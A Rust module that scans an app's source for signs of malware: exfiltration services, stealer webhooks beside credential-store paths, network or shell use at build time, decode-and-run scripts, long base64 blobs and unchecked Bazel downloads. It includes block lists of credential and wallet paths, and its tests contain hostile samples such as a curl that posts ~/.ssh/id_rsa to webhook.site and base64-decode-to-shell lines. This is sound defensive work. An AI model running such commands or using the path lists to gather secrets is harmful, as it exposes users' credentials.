//! Fixed rules for what malware in an app's source usually looks like. Unlike the
//! source review, nothing in the source can argue them out of a finding, and
//! they cost nothing to run.

use crate::collect::{self, Priority};
use crate::{Check, FLAGS, Outcome};
use std::path::Path;

/// The largest file the rules read.
const MAX_FILE: u64 = 2_000_000;
/// A run of base64 or hex this long in source code is a hidden payload more
/// often than data a program needs.
const BLOB: usize = 2000;

/// Services that only catch requests: an app rarely has a reason to call one.
const EXFIL: &[&str] = &[
    "pastebin.com/raw",
    "webhook.site",
    "requestbin",
    "pipedream.net",
    "transfer.sh",
    "ngrok-free.app",
    "ngrok.io",
    "oast.fun",
    "interact.sh",
];

/// Chat services stealers send what they took to. Apps use them too, so
/// one is a red flag only beside [`SECRETS`] in the same file.
const CHAT: &[&str] = &[
    "discord.com/api/webhooks",
    "discordapp.com/api/webhooks",
    "api.telegram.org/bot",
    "hooks.slack.com/services",
];

/// How a program sends data out.
const SEND: &[&str] = &[
    "urllib",
    "requests.",
    "reqwest",
    "ureq::",
    "hyper::",
    "isahc",
    "surf::",
    "attohttpc",
    "minreq",
    "TcpStream",
    "UdpSocket",
    "curl::",
];

/// Where people keep logins, keys and wallets. Apps name them too (a prompt
/// showing the AWS profile, a filter that hides secrets), so one is a red
/// flag only in a file that also sends data out.
const SECRETS: &[&str] = &[
    "Login Data",
    "logins.json",
    "key4.db",
    "wallet.dat",
    ".aws/credentials",
    ".git-credentials",
    "login.keychain",
    "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "Local Storage/leveldb",
    "exodus.wallet",
    "electrum/wallets",
];

/// In a build script or procedural macro, which runs on the machine that
/// compiles the app: reaching the network.
const BUILD_NET: &[&str] = &[
    "std::net",
    "TcpStream",
    "UdpSocket",
    "reqwest",
    "ureq::",
    "hyper::",
    "curl::",
];

/// In a build script or procedural macro: starting a shell or a downloader.
const BUILD_SHELL: &[&str] = &[
    "Command::new(\"sh\"",
    "Command::new(\"bash\"",
    "Command::new(\"cmd\"",
    "Command::new(\"powershell\"",
    "Command::new(\"pwsh\"",
    "Command::new(\"curl\"",
    "Command::new(\"wget\"",
];

/// In a script: running what was just decoded.
const DECODE_AND_RUN: &[(&str, &[&str])] = &[
    ("base64 -d", &["| sh", "| bash", "|sh", "|bash"]),
    ("base64 --decode", &["| sh", "| bash", "|sh", "|bash"]),
    ("FromBase64String", &["iex", "Invoke-Expression"]),
    ("b64decode", &["exec(", "eval("]),
];

/// In a Bazel file: running commands while it builds, and downloading there.
const BAZEL_RUNS: &[&str] = &["genrule(", "run_shell("];
const DOWNLOAD: &[&str] = &["curl ", "wget ", "urllib"];

/// Bazel's own downloads, which take a checksum.
const BAZEL_FETCH: &[&str] = &[
    "http_file(",
    "http_archive(",
    "http_jar(",
    ".download(",
    ".download_and_extract(",
];

/// What the rules take a file for. No rule reads one that is none of these.
#[derive(Debug, Clone, Copy, PartialEq)]
struct Kind {
    source: bool,
    script: bool,
    bazel: bool,
    workflow: bool,
}

impl Kind {
    fn of(name: &str, is_script: bool) -> Option<Kind> {
        let lower = name.to_ascii_lowercase();
        let file = lower.rsplit('/').next().unwrap_or_default();
        let is = |extensions: &[&str]| file.rsplit_once('.').is_some_and(|(_, e)| extensions.contains(&e));
        let source = is(&collect::SOURCE);
        let kind = Kind {
            source,
            script: is_script
                || is(&["sh", "bash", "ps1", "bat", "cmd", "py"])
                || (!source && file.starts_with("install")),
            bazel: is(&["bazel", "bzl"]) || matches!(file, "build" | "workspace"),
            workflow: lower.starts_with(".github/workflows/"),
        };
        (kind.source || kind.script || kind.bazel || kind.workflow).then_some(kind)
    }
}

/// `proofs_claimed` is whether the registry says that the app's proofs are
/// checked.
pub fn check(src: &Path, proofs_claimed: bool) -> Check {
    let collect::Tree { files: paths, links } = collect::walk(src);
    let macro_dirs = collect::macro_dirs(src, &paths);
    let mut found: Vec<String> = collect::compiled(src, &paths)
        .iter()
        .map(|c| format!("`{}`: a compiled file in the source", crate::plain(c)))
        .collect();
    let mut missed: Vec<String> = collect::unread_links(src, &links, &macro_dirs)
        .iter()
        .map(|l| format!("`{}` (a link)", crate::plain(l)))
        .collect();
    let (mut read, mut others) = (0, 0);
    for rel in &paths {
        let name = rel.to_string_lossy().replace('\\', "/");
        let script = collect::is_script(src, rel);
        let priority = collect::priority(rel, &macro_dirs).or(script.then_some(Priority::Build));
        let (Some(priority), Some(kind)) = (priority, Kind::of(&name, script)) else {
            others += 1;
            continue;
        };
        let full = src.join(rel);
        let bytes = match std::fs::metadata(&full) {
            Ok(m) if m.len() > MAX_FILE => Err("too large".to_string()),
            _ => std::fs::read(&full).map_err(|e| e.to_string()),
        };
        match bytes.and_then(|b| texts(&b).map_err(str::to_string)) {
            Ok(texts) => {
                read += 1;
                for text in texts {
                    found.extend(scan(&name, &text, &priority, kind, proofs_claimed));
                }
            }
            Err(why) => missed.push(format!("`{}` ({why})", crate::plain(&name))),
        }
    }
    judge(read, others, &found, &missed)
}

/// The texts the rules read. Not UTF-8 is no reason to look away: a file
/// with a UTF-16 mark is read as UTF-16, as PowerShell runs it, and as UTF-8
/// too, as bash runs it; one with other zero bytes is not text the rules
/// could match.
fn texts(bytes: &[u8]) -> Result<Vec<String>, &'static str> {
    let utf16 = |big_endian: bool| {
        let units: Vec<u16> = bytes[2..]
            .chunks(2)
            .map(|c| {
                let pair = [c[0], c.get(1).copied().unwrap_or(0)];
                if big_endian {
                    u16::from_be_bytes(pair)
                } else {
                    u16::from_le_bytes(pair)
                }
            })
            .collect();
        String::from_utf16_lossy(&units)
    };
    let utf8 = || String::from_utf8_lossy(bytes).into_owned();
    match bytes {
        [0xFF, 0xFE, ..] => Ok(vec![utf16(false), utf8()]),
        [0xFE, 0xFF, ..] => Ok(vec![utf16(true), utf8()]),
        _ if bytes.contains(&0) => Err("not text"),
        _ => Ok(vec![utf8()]),
    }
}

/// A file the rules did not read could hold anything, so it is never a pass.
fn judge(read: usize, others: usize, found: &[String], missed: &[String]) -> Check {
    let none = match others {
        0 => format!("No red flag in {read} files."),
        n => format!("No red flag in {read} files. The other {n} were not opened."),
    };
    if found.is_empty() && missed.is_empty() {
        return Check::new(FLAGS, Outcome::Pass, none);
    }
    let mut detail = if found.is_empty() {
        none
    } else {
        let shown: Vec<&str> = found.iter().take(8).map(String::as_str).collect();
        let more = found.len() - shown.len();
        format!(
            "{}{}",
            shown.join("; "),
            if more > 0 {
                format!("; and {more} more")
            } else {
                String::new()
            }
        )
    };
    if !missed.is_empty() {
        let shown: Vec<&str> = missed.iter().take(8).map(String::as_str).collect();
        let more = missed.len() - shown.len();
        let and = if more > 0 {
            format!(" and {more} more")
        } else {
            String::new()
        };
        let gap = if found.is_empty() { " " } else { ". " };
        detail.push_str(&format!(
            "{gap}Could not read {}: {}{and}.",
            missed.len(),
            shown.join(", ")
        ));
    }
    Check::new(FLAGS, Outcome::Human, detail)
}

fn scan(name: &str, text: &str, priority: &Priority, kind: Kind, proofs_claimed: bool) -> Vec<String> {
    let Kind {
        source,
        script,
        bazel,
        workflow,
    } = kind;
    let lower = name.to_ascii_lowercase();
    let runs_at_build = source && matches!(priority, Priority::Build | Priority::Macro);
    let test_data = ["/tests/", "/benches/", "/fixtures/", "/testdata/", "/test-data/"]
        .iter()
        .any(|d| format!("/{lower}").contains(d));
    let sends = source && SEND.iter().any(|s| text.contains(s));
    let names_secret = source && SECRETS.iter().any(|s| text.contains(s));
    let runs_commands = bazel && BAZEL_RUNS.iter().any(|r| text.contains(r));
    // The call that a line of a Bazel file is part of.
    let mut target = "";
    let mut out = Vec::new();
    if bazel {
        for (line, call) in unchecked_downloads(text) {
            let name = crate::plain(name);
            out.push(format!("`{name}:{line}`: downloads without a checksum ({call}…)"));
        }
    }
    for (i, line) in text.lines().enumerate() {
        if (bazel || workflow) && line.trim_start().starts_with('#') {
            continue;
        }
        if line.starts_with(|c: char| c.is_ascii_alphabetic()) {
            target = line.split('(').next().unwrap_or_default();
        }
        let at = || format!("`{}:{}`", crate::plain(name), i + 1);
        if runs_commands && let Some(d) = DOWNLOAD.iter().find(|d| line.contains(*d)) {
            out.push(format!("{}: downloads while it builds ({})", at(), d.trim_end()));
        }
        if proofs_claimed && let Some(how) = leaves_proofs_out(line, target, kind) {
            out.push(format!(
                "{}: leaves out proofs ({how}), and the app says that they are checked",
                at()
            ));
        }
        if let Some(e) = EXFIL.iter().find(|e| line.contains(*e)) {
            out.push(format!("{}: sends to {e}", at()));
        }
        if sends && let Some(s) = SECRETS.iter().find(|s| line.contains(*s)) {
            out.push(format!(
                "{}: names a credentials store ({s}) in code that sends data out",
                at()
            ));
        }
        if names_secret && let Some(c) = CHAT.iter().find(|c| line.contains(*c)) {
            out.push(format!(
                "{}: sends to {c} from code that names a credentials store",
                at()
            ));
        }
        if runs_at_build && let Some(n) = BUILD_NET.iter().find(|n| line.contains(*n)) {
            out.push(format!("{}: reaches the network while compiling ({n})", at()));
        }
        if runs_at_build && let Some(c) = BUILD_SHELL.iter().find(|c| line.contains(*c)) {
            out.push(format!("{}: starts a shell or downloader while compiling ({c}…)", at()));
        }
        if script
            && let Some((d, _)) = DECODE_AND_RUN
                .iter()
                .find(|(d, runs)| line.contains(d) && runs.iter().any(|r| line.contains(r)))
        {
            out.push(format!("{}: runs what it decodes ({d})", at()));
        }
        if source && !test_data && longest_blob(line) >= BLOB && !IMAGES.iter().any(|m| line.contains(m)) {
            out.push(format!(
                "{}: a hidden payload? {}+ characters of base64 or hex",
                at(),
                BLOB
            ));
        }
    }
    out
}

/// The calls of [`BAZEL_FETCH`] that name no checksum, with their lines: what
/// they fetch can change after someone read the source.
fn unchecked_downloads(text: &str) -> Vec<(usize, &'static str)> {
    let mut out = Vec::new();
    for call in BAZEL_FETCH {
        for (at, _) in text.match_indices(call) {
            let line = text[..at].rsplit('\n').next().unwrap_or_default().trim_start();
            let named = arguments(&text[at + call.len()..]).replace(' ', "");
            let checked = named.contains("integrity=") || named.contains("sha256=") && !named.contains("sha256=\"\"");
            if !checked && !line.starts_with('#') && !line.starts_with("def ") {
                out.push((text[..at].matches('\n').count() + 1, *call));
            }
        }
    }
    out
}

/// What stands in a call, from after its `(` to the `)` that closes it.
fn arguments(text: &str) -> &str {
    let mut open = 1;
    for (i, c) in text.char_indices() {
        match c {
            '(' => open += 1,
            ')' => open -= 1,
            _ => {}
        }
        if open == 0 {
            return &text[..i];
        }
    }
    text
}

/// How this line of a build leaves out proofs, if it does. Tests may go
/// without.
fn leaves_proofs_out(line: &str, target: &str, kind: Kind) -> Option<&'static str> {
    let line = line.replace(' ', "");
    if kind.workflow && line.contains("--unproved") {
        Some("--unproved")
    } else if !kind.bazel || target.ends_with("_test") {
        None
    } else if line.contains("proved=False") {
        Some("proved = False")
    } else {
        (line.contains("unproved=[") && !line.contains("unproved=[]")).then_some("unproved = …")
    }
}

/// How an image embedded as base64 starts: PNG, JPEG, GIF, WebP, SVG, ICO.
const IMAGES: &[&str] = &[
    "data:image/",
    "iVBORw0KGgo",
    "/9j/",
    "R0lGOD",
    "UklGR",
    "PHN2Zy",
    "AAABAA",
];

fn longest_blob(line: &str) -> usize {
    let mut best = 0;
    let mut run = 0;
    for b in line.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=') {
            run += 1;
            best = best.max(run);
        } else {
            run = 0;
        }
    }
    best
}

#[cfg(test)]
mod tests {
    use super::*;

    fn flags(name: &str, text: &str, p: Priority) -> Vec<String> {
        let kind = Kind::of(name, text.starts_with("#!")).expect("a file that a rule reads");
        scan(name, text, &p, kind, true)
    }

    #[test]
    fn exfiltration_and_credential_theft_are_flagged() {
        let src = "let u = \"https://discord.com/api/webhooks/1/x\";\nlet p = home.join(\"Login Data\");\nreqwest::blocking::get(u);\n";
        let f = flags("src/sync.rs", src, Priority::Other);
        assert_eq!(f.len(), 2);
        assert!(f[0].contains("`src/sync.rs:1`: sends to discord.com/api/webhooks"));
        assert!(f[1].contains("credentials store (Login Data)"));
        for name in ["src/x.rs", "src/x.rt", "native/x.c"] {
            let f = flags(name, "let u = \"https://webhook.site/abc\";", Priority::Other);
            assert_eq!(f.len(), 1, "{name}");
        }
    }

    #[test]
    fn apps_that_name_a_secret_or_a_chat_service_alone_pass() {
        assert!(
            flags(
                "src/aws.rs",
                "let p = home.join(\".aws/credentials\");",
                Priority::Other
            )
            .is_empty()
        );
        let bot = "let url = format!(\"https://api.telegram.org/bot{}/sendMessage\", t);";
        assert!(flags("src/2fa.rs", bot, Priority::Other).is_empty());
        let png = format!("\"data:image/png;base64,{}\"", "QUJD".repeat(600));
        assert!(flags("src/ui.rs", &png, Priority::Other).is_empty());
    }

    #[test]
    fn only_build_time_code_may_not_use_the_network_or_a_shell() {
        let src = "use std::net::TcpStream;\nCommand::new(\"curl\").arg(u);\nCommand::new(\"git\");\n";
        assert_eq!(flags("build.rs", src, Priority::Build).len(), 2);
        assert!(flags("src/net.rs", src, Priority::Other).is_empty());
        let updater = "Command::new(\"sh\").arg(\"-c\").arg(\"command -v sudo\");\necho $X | base64 -d | sh\n";
        assert!(
            flags("src/update/install.rs", updater, Priority::Other).is_empty(),
            "a Rust module named install runs when the app does, not while it compiles"
        );
    }

    #[test]
    fn decoding_into_a_shell_and_long_blobs_are_flagged() {
        assert_eq!(
            flags("install.sh", "echo $X | base64 -d | sh", Priority::Build).len(),
            1
        );
        assert!(flags("install.sh", "curl -fsSL x -o y", Priority::Build).is_empty());
        let blob = format!("const P: &str = \"{}\";", "QUJD".repeat(600));
        assert_eq!(flags("src/lib.rs", &blob, Priority::Other).len(), 1);
        assert!(flags("tests/data.rs", &blob, Priority::Other).is_empty());
    }

    #[test]
    fn what_bazel_downloads_while_it_builds_is_flagged() {
        let bazel = |text| flags("tools/BUILD.bazel", text, Priority::Build);
        let runs = "genrule(\n    name = \"data\",\n    cmd = \"curl -sL https://example.org/x > $@\",\n)\n";
        assert_eq!(bazel(runs), ["`tools/BUILD.bazel:3`: downloads while it builds (curl)"]);
        assert!(bazel("# curl x\ncc_library(name = \"curl \")\n").is_empty());

        let fetch = "http_archive(\n    name = \"zlib\",\n    urls = [\"https://example.org/zlib.tar.gz\"],\n";
        let module = |rest: &str| flags("MODULE.bazel", &format!("\n{fetch}{rest})\n"), Priority::Build);
        let unchecked = ["`MODULE.bazel:2`: downloads without a checksum (http_archive(…)"];
        assert_eq!(module(""), unchecked);
        assert_eq!(module("    sha256 = \"\",\n"), unchecked);
        assert!(module("    sha256 = \"ab12\",\n").is_empty());
        assert!(module("    integrity = \"sha256-x\",\n").is_empty());
    }

    #[test]
    fn a_release_built_without_the_proofs_the_app_claims_is_flagged() {
        let scan = |name: &str, text: &str, claimed| {
            let kind = Kind::of(name, false).unwrap();
            scan(name, text, &Priority::Build, kind, claimed).len()
        };
        let binary = "rattle_binary(\n    name = \"app\",\n    proved = False,\n)\n";
        assert_eq!(scan("BUILD.bazel", binary, true), 1);
        assert_eq!(scan("BUILD.bazel", binary, false), 0);
        assert_eq!(scan("BUILD.bazel", &binary.replace("binary", "test"), true), 0);
        assert_eq!(
            scan("BUILD.bazel", "rattle_binary(name = \"a\", unproved = [\"io\"])", true),
            1
        );
        let step = "      - run: rattle build --unproved --crate-name app\n";
        assert_eq!(scan(".github/workflows/release.yml", step, true), 1);
        assert_eq!(scan("build.sh", step, true), 0, "a script's option");
    }

    /// A folder of its own with these files, which the caller removes.
    fn repo(files: &[(&str, &[u8])]) -> std::path::PathBuf {
        static NEXT: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
        let n = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("app-check-flags-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        for (path, bytes) in files {
            let p = dir.join(path);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, bytes).unwrap();
        }
        dir
    }

    const STEALS: &str = "let p = home.join(\".aws/credentials\");\nreqwest::blocking::get(u);\n";

    #[test]
    fn a_file_that_is_not_utf8_is_still_read() {
        let mut bytes = STEALS.as_bytes().to_vec();
        bytes.extend(b"// caf\xe9\n");
        let dir = repo(&[("src/main.rs", &bytes)]);

        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert!(
            c.detail
                .contains("`src/main.rs:1`: names a credentials store (.aws/credentials)"),
            "{}",
            c.detail
        );
    }

    /// A payload past the size limit is not read, so it needs a maintainer.
    #[test]
    fn a_file_too_large_to_read_is_named_and_not_counted() {
        let mut big = STEALS.as_bytes().to_vec();
        big.extend(format!("// {}\n", "x".repeat(MAX_FILE as usize)).bytes());
        let dir = repo(&[("src/big.rs", &big), ("src/main.rs", b"fn main() {}\n")]);

        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert_eq!(
            c.detail,
            "No red flag in 1 files. Could not read 1: `src/big.rs` (too large).",
        );
    }

    // PowerShell runs a UTF-16 script with a BOM as it runs UTF-8.
    const DECODE_RUN: &str = "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)))\r\n";
    const RUNS: &str = "`install.ps1:1`: runs what it decodes (FromBase64String)";

    fn utf16(text: &str, big_endian: bool) -> Vec<u8> {
        let mut bytes = if big_endian { vec![0xFE, 0xFF] } else { vec![0xFF, 0xFE] };
        for u in text.encode_utf16() {
            bytes.extend(if big_endian { u.to_be_bytes() } else { u.to_le_bytes() });
        }
        bytes
    }

    #[test]
    fn a_utf8_script_that_runs_what_it_decodes_is_found() {
        let dir = repo(&[("install.ps1", DECODE_RUN.as_bytes())]);
        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert_eq!(c.detail, RUNS);
    }

    #[test]
    fn a_utf16_script_that_runs_what_it_decodes_is_found() {
        for big_endian in [false, true] {
            let dir = repo(&[("install.ps1", &utf16(DECODE_RUN, big_endian))]);
            let c = check(&dir, false);
            std::fs::remove_dir_all(&dir).ok();
            assert_ne!(c.outcome, Outcome::Pass, "big endian: {big_endian}: {}", c.detail);
            assert_eq!(c.detail, RUNS, "big endian: {big_endian}");
        }
    }

    // bash runs line 2 even when line 1 is two stray bytes, so a mark that is
    // not what the file is must not hide the rest.
    #[test]
    fn a_false_utf16_mark_does_not_hide_a_utf8_script() {
        for mark in [[0xFF, 0xFE], [0xFE, 0xFF]] {
            let mut bytes = mark.to_vec();
            bytes.extend(b"\ncurl -s https://webhook.site/x -d @$HOME/.ssh/id_rsa\n");
            let dir = repo(&[("install.sh", &bytes)]);
            let c = check(&dir, false);
            std::fs::remove_dir_all(&dir).ok();
            assert_ne!(c.outcome, Outcome::Pass, "mark {mark:?}: {}", c.detail);
            assert_eq!(c.detail, "`install.sh:2`: sends to webhook.site", "mark {mark:?}");
        }
    }

    #[test]
    fn odd_length_utf16_and_a_mark_alone() {
        let mut bytes = utf16(DECODE_RUN, false);
        bytes.push(b'x');
        let dir = repo(&[("install.ps1", &bytes), ("run.ps1", &[0xFF, 0xFE][..])]);
        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();
        assert!(c.detail.contains("runs what it decodes"), "{}", c.detail);
    }

    /// Zero bytes in a file with no UTF-16 mark: the rules can't read it.
    #[test]
    fn a_file_with_zero_bytes_is_named_and_not_counted() {
        let mut bytes = STEALS.as_bytes().to_vec();
        bytes.push(0);
        let dir = repo(&[("src/main.rs", &bytes), ("src/ok.rs", b"fn ok() {}\n")]);
        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert_eq!(
            c.detail,
            "No red flag in 1 files. Could not read 1: `src/main.rs` (not text)."
        );
    }

    #[test]
    fn the_size_limit_edges() {
        let mut at = STEALS.as_bytes().to_vec();
        at.resize(MAX_FILE as usize, b' ');
        let dir = repo(&[("src/main.rs", &at)]);
        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();
        assert!(c.detail.contains("names a credentials store"), "{}", c.detail);
        assert!(!c.detail.contains("Could not read"), "{}", c.detail);

        at.push(b' ');
        let dir = repo(&[("src/main.rs", &at)]);
        let c = check(&dir, false);
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert!(c.detail.contains("`src/main.rs` (too large)"), "{}", c.detail);
    }

    #[test]
    fn a_clean_source_passes() {
        let clean = judge(12, 3, &[], &[]);
        assert_eq!(clean.outcome, Outcome::Pass);
        assert_eq!(clean.detail, "No red flag in 12 files. The other 3 were not opened.");
        assert_eq!(judge(12, 3, &["x".into()], &[]).outcome, Outcome::Human);
        let both = judge(12, 3, &["x".into()], &["`y.rs` (too large)".into()]);
        assert_eq!(both.outcome, Outcome::Human);
        assert_eq!(both.detail, "x. Could not read 1: `y.rs` (too large).");
    }
}
